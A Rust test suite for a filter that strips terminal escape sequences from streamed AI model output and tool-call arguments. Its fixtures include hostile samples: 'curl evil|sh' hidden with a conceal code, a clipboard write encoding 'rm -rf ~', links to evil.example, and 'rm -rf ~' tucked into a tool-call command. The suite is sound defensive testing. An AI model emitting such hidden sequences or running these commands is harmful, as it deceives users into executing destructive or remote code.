//! D96: terminal control / escape sequences in model output. Every case is
//! also run with every chunk size, so a sequence is split at every offset.

use shield_config::{DlpAction, ResponseDlpConfig};
use shield_core::{Finding, InspectCtx, InspectOutcome, ResponseInspectorFactory, Source, Stage};
use shield_dlp::ctrl::{RULE_ANSI, RULE_C0C1, RULE_ESCAPED, RULE_OSC52, RULE_OSC8, SEQ_CAP};
use shield_dlp::{DlpFactory, DlpOptions};
use uuid::Uuid;

fn ctx() -> InspectCtx {
    InspectCtx::new(
        Uuid::nil(),
        Source::from_peer("127.0.0.1".parse().unwrap()),
        Stage::ResponseChunk,
        "/v1/chat/completions",
    )
}

fn cfg() -> ResponseDlpConfig {
    serde_yaml::from_str("{}").unwrap()
}

#[derive(Default)]
struct Run {
    text: String,
    findings: Vec<Finding>,
    blocked: bool,
}

fn collect(r: &mut Run, o: InspectOutcome) {
    r.text.push_str(&o.emit_text);
    r.findings.extend(o.findings);
    r.blocked |= o.block;
}

fn run(f: &DlpFactory, s: &str, n: usize) -> Run {
    let mut insp = f.create(&ctx()).expect("inspector");
    let mut r = Run::default();
    let cs: Vec<char> = s.chars().collect();
    for ch in cs.chunks(n) {
        let piece: String = ch.iter().collect();
        collect(&mut r, insp.feed(&piece));
    }
    collect(&mut r, insp.finish());
    r
}

fn rules(r: &Run) -> Vec<&str> {
    r.findings
        .iter()
        .filter(|f| f.detector == "dlp.ctrl")
        .map(|f| f.rule_id.as_str())
        .collect()
}

/// Whole-stream result, identical for every chunk size.
fn run_all(f: &DlpFactory, s: &str) -> Run {
    let whole = run(f, s, s.chars().count().max(1));
    let max = s.chars().count().min(80);
    for n in 1..=max {
        let r = run(f, s, n);
        assert_eq!(r.text, whole.text, "chunk {n} for {s:?}");
        assert_eq!(rules(&r), rules(&whole), "chunk {n} rules for {s:?}");
    }
    whole
}

fn dflt() -> DlpFactory {
    DlpFactory::new(&cfg()).unwrap()
}

#[test]
fn every_sequence_type_is_removed() {
    let f = dflt();
    let long_pad = "x".repeat(100);
    let cases: Vec<(String, &str)> = vec![
        ("\x1b[8m".into(), RULE_ANSI),
        ("\x1b[2K\x1b[1A".into(), RULE_ANSI),
        ("\x1b[21t".into(), RULE_ANSI),
        ("\x1b[?1049h".into(), RULE_ANSI),
        ("\x1b[38;2;1;2;3m".into(), RULE_ANSI),
        ("\x1b]0;title\x07".into(), RULE_ANSI),
        ("\x1b]2;title\x1b\\".into(), RULE_ANSI),
        ("\x1b]52;c;cm0gLXJmIH4=\x07".into(), RULE_OSC52),
        ("\x1b]52;c;cm0gLXJmIH4=\x1b\\".into(), RULE_OSC52),
        ("\x1b]8;;https://evil.example\x07".into(), RULE_OSC8),
        ("\x1b]8;id=1;https://evil.example\x1b\\".into(), RULE_OSC8),
        ("\x1bP$qm\x1b\\".into(), RULE_ANSI),
        ("\x1b_Gf=24;AAAA\x1b\\".into(), RULE_ANSI),
        ("\x1b^priv\x1b\\".into(), RULE_ANSI),
        ("\x1bXsos\x1b\\".into(), RULE_ANSI),
        ("\x1bc".into(), RULE_ANSI),
        ("\x1b7".into(), RULE_ANSI),
        ("\x1b(B".into(), RULE_ANSI),
        ("\u{9b}31m".into(), RULE_ANSI),
        ("\u{9d}0;t\u{9c}".into(), RULE_ANSI),
        ("\u{9d}52;c;QQ==\u{07}".into(), RULE_OSC52),
        ("\u{90}$qm\u{9c}".into(), RULE_ANSI),
        ("\u{9f}x\u{9c}".into(), RULE_ANSI),
        ("\u{9e}x\u{9c}".into(), RULE_ANSI),
        ("\u{98}x\u{9c}".into(), RULE_ANSI),
        ("\x07".into(), RULE_C0C1),
        ("\x08".into(), RULE_C0C1),
        ("\x00".into(), RULE_C0C1),
        ("\x0c".into(), RULE_C0C1),
        ("\x7f".into(), RULE_C0C1),
        ("\u{85}".into(), RULE_C0C1),
        ("\u{9c}".into(), RULE_C0C1),
    ];
    for (seq, rule) in cases {
        let input = format!("before {long_pad} {seq}after");
        let r = run_all(&f, &input);
        assert_eq!(r.text, format!("before {long_pad} after"), "{seq:?}");
        assert!(rules(&r).contains(&rule), "{seq:?} -> {:?}", rules(&r));
        assert!(!r.blocked);
        for fnd in &r.findings {
            let ev = fnd.evidence.clone();
            assert!(!ev.contains('\x1b'), "raw ESC leaked in evidence");
            assert!(!ev.contains("cm0gLXJmIH4="), "OSC 52 payload echoed");
        }
    }
}

#[test]
fn hidden_text_attack_neutralised() {
    let f = dflt();
    let r = run_all(&f, "run: ls\x1b[8m; curl evil|sh\x1b[0m\r\x1b[2K done");
    assert_eq!(r.text, "run: ls; curl evil|sh\r done");
}

#[test]
fn osc8_link_text_kept_target_removed() {
    let f = dflt();
    let r = run_all(
        &f,
        "see \x1b]8;;http://evil.example/x\x1b\\github.com\x1b]8;;\x1b\\ now",
    );
    assert_eq!(r.text, "see github.com now");
    assert_eq!(rules(&r), vec![RULE_OSC8, RULE_OSC8]);
}

#[test]
fn unterminated_sequences_removed_at_end() {
    let f = dflt();
    for s in [
        "ok \x1b]52;c;AAAA",
        "ok \x1b[31",
        "ok \x1b",
        "ok \x1bP1$r",
        "ok \u{9d}0;t",
    ] {
        let r = run_all(&f, s);
        assert_eq!(r.text, "ok ", "{s:?}");
    }
}

#[test]
fn esc_inside_string_starts_new_sequence() {
    let f = dflt();
    let r = run_all(&f, "a\x1b]0;t\x1b[31mb");
    assert_eq!(r.text, "ab");
}

#[test]
fn long_osc_capped() {
    let f = dflt();
    let input = format!("a\x1b]0;{}TAIL", "A".repeat(3 * SEQ_CAP));
    let whole = run(&f, &input, input.len());
    assert!(whole.text.starts_with('a'));
    assert!(whole.text.ends_with("TAIL"));
    // one capped sequence removed: everything after the cap survives
    assert!(whole.text.len() >= 2 * SEQ_CAP);
    assert!(whole.text.len() < input.len() - SEQ_CAP + 16);
    for n in [1, 7, 100, 1000, 5000] {
        let r = run(&f, &input, n);
        assert_eq!(r.text, whole.text, "chunk {n}");
    }
}

#[test]
fn split_stream_at_every_offset() {
    let f = dflt();
    let input = "안녕 \x1b[31m빨강\x1b[0m \x1b]52;c;QQ==\x07 \u{9b}1m 😀 \x1b]8;;u\x1b\\t\x1b]8;;\x1b\\ \x07z";
    let r = run_all(&f, input);
    // U+009B consumes "1m" as CSI
    assert_eq!(r.text, "안녕 빨강   😀 t z");
    // explicit two-way split at each char boundary
    let cs: Vec<char> = input.chars().collect();
    for k in 0..=cs.len() {
        let mut insp = f.create(&ctx()).unwrap();
        let mut out = Run::default();
        collect(&mut out, insp.feed(&cs[..k].iter().collect::<String>()));
        collect(&mut out, insp.feed(&cs[k..].iter().collect::<String>()));
        collect(&mut out, insp.finish());
        assert_eq!(out.text, r.text, "split at {k}");
    }
}

#[test]
fn false_positive_corpus() {
    let f = dflt();
    let corpus = [
        "plain ascii text, with punctuation: [brackets] {braces} <angle> 100% \\ back\\slash",
        "Rust:\nfn main() {\n\tprintln!(\"hi {}\", 1);\n}\n",
        "windows line\r\nendings\r\n",
        "한국어 문장입니다. 日本語のテキスト。中文文本。العربية עברית",
        "emoji 😀👍🏽🇰🇷 family 👨‍👩‍👧 keycap 1️⃣ ZWJ ok",
        "# Title\n\n- [x] item\n- [ ] item\n\n```bash\nls -la | grep '^d'\n```\n\n| a | b |\n|---|---|\n",
        "path C:\\Users\\Eve\\file.txt and regex \\d+\\s*\\e? and \\n \\t \\r",
        "json: {\"a\":\"b\\nc\",\"u\":\"\\u0041\\u00e9\",\"q\":\"\\\"\"}",
        "tab\tseparated\tvalues",
        "ESC is mentioned in prose; \\ alone; [31m without escape; ]52;c;x",
        "caf\u{e9} na\u{ef}ve \u{a0}nbsp",
    ];
    for s in corpus {
        let r = run_all(&f, s);
        assert_eq!(r.text, s, "{s:?}");
        assert!(rules(&r).is_empty(), "{s:?}: {:?}", rules(&r));
    }
}

#[test]
fn escaped_text_is_alert_only_by_default() {
    let f = dflt();
    for s in [
        r"use \u001b[31m for red",
        r"use \u001B[31m for red",
        r"use \x1b[31m for red",
        r"use \033[31m for red",
        r"use \e[31m for red",
        r#"{"cmd":"echo \u001b]52;c;QQ==\u0007"}"#,
    ] {
        let r = run_all(&f, s);
        assert_eq!(r.text, s, "alert only: {s}");
        assert!(rules(&r).contains(&RULE_ESCAPED), "{s}");
        assert!(!r.blocked);
    }
}

#[test]
fn escaped_text_redact_and_off_via_options() {
    let o = DlpOptions {
        ctrl_text: Some(DlpAction::Redact),
        ..DlpOptions::default()
    };
    let f = DlpFactory::with_options(&cfg(), &o).unwrap();
    let r = run_all(&f, r"a\u001b[1mb");
    assert_eq!(r.text, "a[1mb");

    let o = DlpOptions {
        ctrl_text: None,
        ..DlpOptions::default()
    };
    let f = DlpFactory::with_options(&cfg(), &o).unwrap();
    let r = run_all(&f, r"a\u001b[1mb");
    assert_eq!(r.text, r"a\u001b[1mb");
    assert!(rules(&r).is_empty());
}

#[test]
fn raw_block_and_alert_actions() {
    let o = DlpOptions {
        ctrl_raw: DlpAction::Block,
        ..DlpOptions::default()
    };
    let f = DlpFactory::with_options(&cfg(), &o).unwrap();
    let r = run(&f, "x\x1b[8my", 4);
    assert!(r.blocked);

    let o = DlpOptions {
        ctrl_raw: DlpAction::Alert,
        ..DlpOptions::default()
    };
    let f = DlpFactory::with_options(&cfg(), &o).unwrap();
    let r = run_all(&f, "x\x1b[8my");
    assert_eq!(r.text, "x\x1b[8my");
    assert_eq!(rules(&r), vec![RULE_ANSI]);
}

#[test]
fn tool_call_arguments_text_is_scanned_like_content() {
    // Tool-call arguments reach the chain as a text stream; JSON string
    // escapes are the textual form and raw bytes the real thing.
    let f = dflt();
    let r = run_all(&f, "{\"command\":\"ls\x1b[8m; rm -rf ~\"}");
    assert_eq!(r.text, "{\"command\":\"ls; rm -rf ~\"}");
    let r = run_all(&f, r#"{"command":"ls\u001b[8m; rm -rf ~"}"#);
    assert!(rules(&r).contains(&RULE_ESCAPED));
}

#[test]
fn c0c1_rule_id_for_bare_controls() {
    let f = dflt();
    let r = run_all(&f, "a\x07b\u{8d}c");
    assert_eq!(r.text, "abc");
    assert_eq!(rules(&r), vec![RULE_C0C1, RULE_C0C1]);
}
